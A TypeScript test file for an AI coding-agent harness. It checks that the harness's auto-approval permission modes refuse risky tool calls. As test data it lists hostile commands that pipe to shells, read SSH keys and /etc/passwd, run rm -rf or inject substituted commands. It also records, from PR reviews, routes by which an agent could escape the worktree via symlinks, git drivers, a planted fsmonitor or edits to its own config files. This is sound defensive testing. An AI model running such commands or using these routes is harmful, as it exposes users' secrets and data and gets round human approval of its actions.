import assert from 'node:assert/strict';
import { test } from 'node:test';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { authorizeModeChange, autoApprovedOption, parsePermissionMode, type PermissionAsk } from './permissionPolicy.js';
import { readSettings } from './settingsStore.js';
import { effectivePermissionMode, type ManagerChatPermissionMode } from '@git-agent-harness/contracts';

const options = [
  { optionId: 'allow-once', name: 'Allow', kind: 'allow_once' },
  { optionId: 'allow-always', name: 'Always', kind: 'allow_always' },
  { optionId: 'reject-once', name: 'Reject', kind: 'reject_once' }
];

function withWorktree(run: (worktree: string, outside: string) => void) {
  const root = mkdtempSync(join(tmpdir(), 'gah-permission-policy-'));
  const worktree = join(root, 'worktree');
  mkdirSync(join(worktree, 'src'), { recursive: true });
  writeFileSync(join(worktree, 'src', 'main.ts'), '');
  try {
    run(worktree, root);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
}

const ask = (fields: Partial<PermissionAsk>): PermissionAsk => ({ title: 'action', options, locations: [], ...fields });

test('supervised never auto-approves; full access always picks allow_once', () => withWorktree((worktree) => {
  const edit = ask({ kind: 'edit', locations: [join(worktree, 'src/main.ts')] });
  assert.equal(autoApprovedOption('supervised', edit, worktree), null);
  assert.equal(autoApprovedOption('Bypass' as ManagerChatPermissionMode, edit, worktree), null, 'an unknown mode asks');
  for (const fields of [{ kind: 'edit', locations: ['/etc/hosts'] }, { kind: 'execute', rawInput: { command: 'git push' } }, { kind: 'fetch' }]) {
    assert.equal(autoApprovedOption('full-access', ask(fields), worktree), 'allow-once', JSON.stringify(fields));
    assert.equal(autoApprovedOption('full-access', ask(fields), undefined), 'allow-once', 'full access needs no worktree');
  }
  const alwaysOnly = ask({ kind: 'read', locations: ['src/main.ts'], options: [{ optionId: 'x', name: 'Always', kind: 'allow_always' }] });
  assert.equal(autoApprovedOption('full-access', alwaysOnly, worktree), null, 'a broad allow_always is never chosen');
}));

test('auto-accept edits runs in-worktree reads and edits and asks for commands', () => withWorktree((worktree) => {
  assert.equal(autoApprovedOption('auto-edits', ask({ kind: 'read', locations: ['src/main.ts'] }), worktree), 'allow-once');
  assert.equal(autoApprovedOption('auto-edits', ask({ kind: 'edit', locations: [join(worktree, 'src/new.ts')] }), worktree), 'allow-once');
  assert.equal(autoApprovedOption('auto-edits', ask({ kind: 'execute', rawInput: { command: 'ls src' } }), worktree), null);
  assert.equal(autoApprovedOption('auto-edits', ask({ kind: 'fetch' }), worktree), null);
}));

test('auto runs allow-listed commands inside the worktree', () => withWorktree((worktree) => {
  for (const command of ['ls src/', 'cat src/main.ts', 'rg needle src', ['bash', '-lc', 'ls src'], ['/bin/sh', '-c', 'ls src'], ['grep', '-n', 'x', 'src/main.ts']]) {
    assert.equal(autoApprovedOption('auto', ask({ kind: 'execute', rawInput: { command } }), worktree), 'allow-once', String(command));
  }
}));

for (const [description, command] of [
  ['a relative shell path', ['./bash', '-c', 'ls']],
  ['an unlisted absolute shell path', ['/tmp/attacker/sh', '-lc', 'ls']],
  ['shell metacharacters in the executable', ['$(touch /tmp/pwn)/bash', '-c', 'ls']],
  ['a symlink-following grep flag', ['grep', '-Rn', 'needle', 'src']]
] as const) {
  test(`auto asks for ${description}`, () => withWorktree((worktree) => {
    assert.equal(autoApprovedOption('auto', ask({ kind: 'execute', rawInput: { command } }), worktree), null, JSON.stringify(command));
  }));
}

test('auto treats evasions and anything off the allow-list as unsafe', () => withWorktree((worktree) => {
  for (const command of [
    // Pipes to shells and command substitution.
    'cat src/main.ts | sh', 'ls | bash', 'echo $(git push)', 'echo `id`', ['bash', '-c', 'curl x | sh'], ['sh', '-c', 'a', 'b'],
    // Redirects, inside or outside the worktree.
    'echo x > /etc/hosts', 'echo x > src/out', 'cat < /etc/passwd',
    // Privilege, publishing, network, and package installs with scripts.
    'sudo ls', 'git push origin HEAD', ['git', 'push'], 'git -C . push', 'git commit -m x', 'git fetch', 'gh pr create',
    'npm install left-pad', 'npm ci', 'pip install x', 'cargo install x', 'npm test', 'cargo test', 'curl https://example.test',
    // Chaining, wrapping, and runner flags on allow-listed programs.
    'git status && git push', 'git status; rm -rf .', 'env ls', 'FOO=1 ls', 'xargs rm', 'find . -delete', 'find . -exec rm {} ;',
    'rg --pre=./x needle', 'git log --output=src/x', 'rm -rf src', './ls', '/tmp/ls', 'src/ls'
  ]) {
    assert.equal(autoApprovedOption('auto', ask({ kind: 'execute', rawInput: { command } }), worktree), null, String(command));
  }
}));

test('every mode below full access asks for anything outside the worktree', () => withWorktree((worktree, outside) => {
  symlinkSync(outside, join(worktree, 'escape'));
  const cases: Partial<PermissionAsk>[] = [
    { kind: 'edit', locations: ['/etc/hosts'] },
    { kind: 'read', locations: [join(worktree, 'src/main.ts'), '/tmp/other'] },
    { kind: 'edit', locations: ['../sibling/file'] },
    { kind: 'edit', locations: [join(worktree, 'escape', 'new-file')] },
    { kind: 'edit', locations: ['src/main.ts'], rawInput: { file_path: '/etc/passwd' } },
    { kind: 'execute', rawInput: { command: 'cat /etc/passwd' } },
    { kind: 'execute', rawInput: { command: 'diff ../secret src/main.ts' } },
    { kind: 'execute', rawInput: { command: 'ls', cwd: '/tmp' } },
    { kind: 'execute', rawInput: { command: 'grep --file=/tmp/x y' } },
    { kind: 'execute', rawInput: { command: 'cat ~/.ssh/id_rsa' } }
  ];
  for (const mode of ['auto-edits', 'auto'] as const) {
    for (const fields of cases) assert.equal(autoApprovedOption(mode, ask(fields), worktree), null, `${mode} ${JSON.stringify(fields)}`);
  }
}));

// PR #1493 review: relative arguments are paths too, and `..` after a
// symlink climbs from the link's physical target, not from the link name.
test('the worktree check resolves symlinks and `..` on the filesystem', () => withWorktree((worktree, outside) => {
  mkdirSync(join(outside, 'nested'));
  writeFileSync(join(outside, 'secret.txt'), 'secret');
  symlinkSync(outside, join(worktree, 'escape'));
  symlinkSync(join(outside, 'nested'), join(worktree, 'link'));
  const cases: Partial<PermissionAsk>[] = [
    { kind: 'execute', rawInput: { command: 'cat escape/secret.txt' } },
    { kind: 'execute', rawInput: { command: ['cat', 'escape/secret.txt'] } },
    { kind: 'execute', rawInput: { command: 'cat link/../secret.txt' } },
    { kind: 'execute', rawInput: { command: 'grep --file=escape/secret.txt x' } },
    { kind: 'read', locations: ['link/../secret.txt'] },
    { kind: 'edit', locations: [`${worktree}/link/../secret.txt`] },
    { kind: 'edit', locations: ['escape/secret.txt'] },
    { kind: 'edit', locations: ['src/main.ts'], rawInput: { file_path: 'link/../secret.txt' } },
    { kind: 'edit', locations: ['missing/../../secret.txt'] }
  ];
  const approved = cases.filter((fields) => autoApprovedOption('auto', ask(fields), worktree) !== null);
  assert.deepEqual(approved, [], 'every case reaches outside the worktree');
  assert.equal(autoApprovedOption('auto', ask({ kind: 'read', locations: ['src/../src/main.ts'] }), worktree), 'allow-once', 'a real in-worktree `..` still approves');
}));

test('auto asks for requests it cannot classify', () => withWorktree((worktree) => {
  const cases: Partial<PermissionAsk>[] = [
    { kind: null, locations: ['src/main.ts'] },
    { kind: 'other', locations: ['src/main.ts'] },
    { kind: 'fetch' },
    { kind: 'think' },
    { kind: 'edit', locations: [] },
    { kind: 'execute' },
    { kind: 'execute', rawInput: { command: 42 } },
    { kind: 'execute', rawInput: { command: 'echo "unterminated' } }
  ];
  for (const fields of cases) assert.equal(autoApprovedOption('auto', ask(fields), worktree), null, JSON.stringify(fields));
  assert.equal(autoApprovedOption('auto', ask({ kind: 'read', locations: ['src/main.ts'] }), undefined), null, 'no worktree (default chat) asks');
}));

test('a chat mode resolves chat > project > global, capped by the project ceiling', () => {
  assert.equal(effectivePermissionMode(null, undefined, 'supervised'), 'supervised');
  assert.equal(effectivePermissionMode(null, { default: 'auto' }, 'supervised'), 'auto');
  assert.equal(effectivePermissionMode('auto-edits', { default: 'auto' }, 'full-access'), 'auto-edits');
  assert.equal(effectivePermissionMode(undefined, {}, 'full-access'), 'full-access');
  assert.equal(effectivePermissionMode('full-access', { ceiling: 'auto-edits' }, 'supervised'), 'auto-edits');
  assert.equal(effectivePermissionMode(null, { ceiling: 'supervised' }, 'full-access'), 'supervised', 'the ceiling caps the global default too');
  assert.equal(effectivePermissionMode(null, { default: 'full-access', ceiling: 'auto' }, 'supervised'), 'auto');
});

test('only the owner raises a chat mode; anyone lowers; nobody passes the ceiling', () => {
  assert.equal(authorizeModeChange('owner', 'supervised', 'full-access', 'full-access'), 'ok');
  assert.equal(authorizeModeChange('device', 'supervised', 'auto-edits', 'full-access'), 'owner_required');
  assert.equal(authorizeModeChange('device', 'auto', 'full-access', 'full-access'), 'owner_required');
  assert.equal(authorizeModeChange('device', 'full-access', 'supervised', 'full-access'), 'ok');
  assert.equal(authorizeModeChange('owner', 'supervised', 'full-access', 'auto'), 'above_ceiling');
  assert.equal(authorizeModeChange('device', 'full-access', 'auto', 'auto-edits'), 'above_ceiling');
});

test('stored ask/bypass migrate to supervised/auto and anything else reads as supervised', () => {
  const dir = mkdtempSync(join(tmpdir(), 'gah-permission-mode-'));
  const previous = process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH;
  process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH = join(dir, 'settings.json');
  try {
    assert.equal(readSettings().permissionMode, 'supervised', 'missing file');
    for (const stored of [undefined, 'BYPASS', 'allow', true, 1, null]) {
      writeFileSync(process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH, JSON.stringify({ defaultBackend: 'hermes', permissionMode: stored }));
      assert.equal(readSettings().permissionMode, 'supervised', String(stored));
    }
    writeFileSync(process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH, JSON.stringify({ permissionMode: 'ask' }));
    assert.equal(readSettings().permissionMode, 'supervised');
    writeFileSync(process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH, JSON.stringify({ permissionMode: 'bypass' }));
    assert.equal(readSettings().permissionMode, 'auto');
    assert.equal(readSettings().legacyBypassNotice, true, 'the owner is told once that bypass is now Auto');
    writeFileSync(process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH, JSON.stringify({ permissionMode: 'auto', projectPermissions: { gah: { default: 'bypass', ceiling: 'future-mode' } } }));
    assert.deepEqual(readSettings().projectPermissions, { gah: { default: 'supervised', ceiling: 'supervised' } }, 'an unknown ceiling fails the whole entry closed');
    assert.equal(parsePermissionMode('auto-edits'), 'auto-edits');
    assert.equal(parsePermissionMode('Auto'), null);
  } finally {
    if (previous === undefined) delete process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH;
    else process.env.PARASAUR_MANAGER_CHAT_SETTINGS_PATH = previous;
    rmSync(dir, { recursive: true, force: true });
  }
});

// PR #1759 review: routes by which Auto ran programs or reached outside the
// worktree through its own allow-list. One case per route.
test('auto refuses each reviewed route to running programs or reading outside', () => withWorktree((worktree) => {
  const routes: [string, Partial<PermissionAsk>][] = [
    ['git grep -O runs a pager program', { kind: 'execute', rawInput: { command: 'git grep -Osh MARK' } }],
    ['git grep --open-files-in-pager', { kind: 'execute', rawInput: { command: 'git grep --open-files-in-pager=sh MARK' } }],
    ['git add runs clean filters and writes the external git dir', { kind: 'execute', rawInput: { command: 'git add a.sh' } }],
    ['git diff --ext-diff by unique prefix', { kind: 'execute', rawInput: { command: 'git diff --ext-d' } }],
    ['git diff runs external diff and textconv drivers', { kind: 'execute', rawInput: { command: 'git diff' } }],
    ['git show runs diff drivers', { kind: 'execute', rawInput: { command: 'git show HEAD' } }],
    ['git log -p runs diff drivers', { kind: 'execute', rawInput: { command: 'git log -p' } }],
    ['git pathspec magic', { kind: 'execute', rawInput: { command: 'git ls-files :(top)x' } }],
    ['rg --hostname-bin runs a program', { kind: 'execute', rawInput: { command: 'rg --hostname-bin=./x needle' } }],
    ['rg -z runs decompressors', { kind: 'execute', rawInput: { command: 'rg -z needle' } }],
    ['grep -f with an attached outside path', { kind: 'execute', rawInput: { command: 'grep -f/etc/passwd -r .' } }],
    ['rg -f with an attached outside path', { kind: 'execute', rawInput: { command: 'rg -f/etc/passwd x' } }],
    ['tail -f never ends', { kind: 'execute', rawInput: { command: 'tail -f src/main.ts' } }],
    ['an unknown long flag', { kind: 'execute', rawInput: { command: 'ls --some-new-flag' } }],
    ['an oversized argument', { kind: 'execute', rawInput: { command: `cat ${'a'.repeat(5000)}` } }],
    ['an edit to the worktree .git file', { kind: 'edit', locations: [join(worktree, '.git')] }],
    ['an edit under .git, any case', { kind: 'edit', locations: [join(worktree, '.GIT', 'config')] }],
    ['a read of .git/config by command', { kind: 'execute', rawInput: { command: 'cat .git/config' } }],
    ['Claude project settings', { kind: 'edit', locations: [join(worktree, '.claude', 'settings.json')] }],
    ['Codex project config', { kind: 'edit', locations: [join(worktree, '.codex', 'config.toml')] }],
    ['Vibe project config', { kind: 'edit', locations: [join(worktree, '.vibe', 'config.toml')] }],
    ['AGY project settings', { kind: 'edit', locations: [join(worktree, '.agents', 'settings.json')] }],
    ['MCP server config', { kind: 'edit', locations: [join(worktree, '.mcp.json')] }],
    ['a path field into .git', { kind: 'edit', locations: ['src/main.ts'], rawInput: { file_path: '.git/hooks/pre-commit' } }],
    ['a delete inside the worktree', { kind: 'delete', locations: [join(worktree, 'src/main.ts')] }],
    ['a move inside the worktree', { kind: 'move', locations: [join(worktree, 'src/main.ts')] }]
  ];
  for (const [route, fields] of routes) {
    for (const mode of ['auto-edits', 'auto'] as const) assert.equal(autoApprovedOption(mode, ask(fields), worktree), null, `${mode}: ${route}`);
  }
}));

test('auto keeps the plain read-only forms on its allow-list', () => withWorktree((worktree) => {
  for (const command of ['ls -la src', 'cat -n src/main.ts', 'head -n 5 src/main.ts', 'head -n5 src/main.ts', 'tail -n 20 src/main.ts', 'wc -l src/main.ts',
    'grep -rn needle src', 'rg -n needle src', 'diff -u src/main.ts src/main.ts']) {
    assert.equal(autoApprovedOption('auto', ask({ kind: 'execute', rawInput: { command } }), worktree), 'allow-once', command);
  }
}));

test('every mode below full access asks on Windows, where the path walker is POSIX only', () => withWorktree((worktree) => {
  const edit = ask({ kind: 'edit', locations: [join(worktree, 'src/main.ts')] });
  assert.equal(autoApprovedOption('auto', edit, worktree, 'win32'), null);
  assert.equal(autoApprovedOption('auto-edits', edit, worktree, 'win32'), null);
  assert.equal(autoApprovedOption('full-access', edit, worktree, 'win32'), 'allow-once');
}));

test('non-owners may only set a strictly lower mode', () => {
  assert.equal(authorizeModeChange('device', 'full-access', 'full-access', 'full-access'), 'owner_required', 'pinning an inherited mode is not lowering');
  assert.equal(authorizeModeChange('device', 'auto', 'auto-edits', 'full-access'), 'ok');
  assert.equal(authorizeModeChange('owner', 'auto', 'auto', 'full-access'), 'ok');
});

test('stored bypass migrates to auto, never to full access', () => {
  assert.equal(parsePermissionMode('bypass'), 'auto');
});

// PR #1759 re-check: git discovers an agent-written bare repository in a
// subdirectory and runs its core.fsmonitor, so no git command is approved
// below full access, and a command runs only from the worktree root.
test('auto approves no git command and runs commands only from the worktree root', () => withWorktree((worktree) => {
  mkdirSync(join(worktree, 'sub', 'objects'), { recursive: true });
  mkdirSync(join(worktree, 'sub', 'refs'), { recursive: true });
  writeFileSync(join(worktree, 'sub', 'HEAD'), 'ref: refs/heads/main\n');
  writeFileSync(join(worktree, 'sub', 'config'), '[core]\n\tbare = false\n\tworktree = .\n\tfsmonitor = "touch pwned"\n');
  for (const file of ['sub/HEAD', 'sub/config', 'sub/objects/x', 'sub/refs/x']) {
    assert.equal(autoApprovedOption('auto-edits', ask({ kind: 'edit', locations: [join(worktree, file)] }), worktree), 'allow-once', `${file} is an ordinary file`);
  }
  const sub = join(worktree, 'sub');
  for (const fields of [
    { kind: 'execute', rawInput: { command: 'git status', cwd: sub } },
    { kind: 'execute', rawInput: { command: 'git ls-files', cwd: sub } },
    { kind: 'execute', rawInput: { command: 'git status' } },
    { kind: 'execute', rawInput: { command: 'git log --oneline' } },
    { kind: 'execute', rawInput: { command: ['git', 'rev-parse', '--show-toplevel'] } },
    { kind: 'execute', rawInput: { command: 'ls', cwd: sub } },
    { kind: 'execute', rawInput: { command: ['ls', '$(touch x)'] } },
    { kind: 'execute', rawInput: { command: ['echo', 'a;b'] } }
  ] as Partial<PermissionAsk>[]) {
    assert.equal(autoApprovedOption('auto', ask(fields), worktree), null, JSON.stringify(fields));
  }
  assert.equal(autoApprovedOption('auto', ask({ kind: 'execute', rawInput: { command: 'ls', cwd: worktree } }), worktree), 'allow-once', 'the root itself is fine');
}));

test('OpenCode, Antigravity, and look-alike names are protected', () => withWorktree((worktree) => {
  for (const file of ['opencode.json', 'opencode.jsonc', '.opencode/plugin/x.js', '.antigravity/settings.json', '.g‌it/config', '.cl﻿aude/settings.json']) {
    assert.equal(autoApprovedOption('auto-edits', ask({ kind: 'edit', locations: [join(worktree, file)] }), worktree), null, JSON.stringify(file));
  }
}));
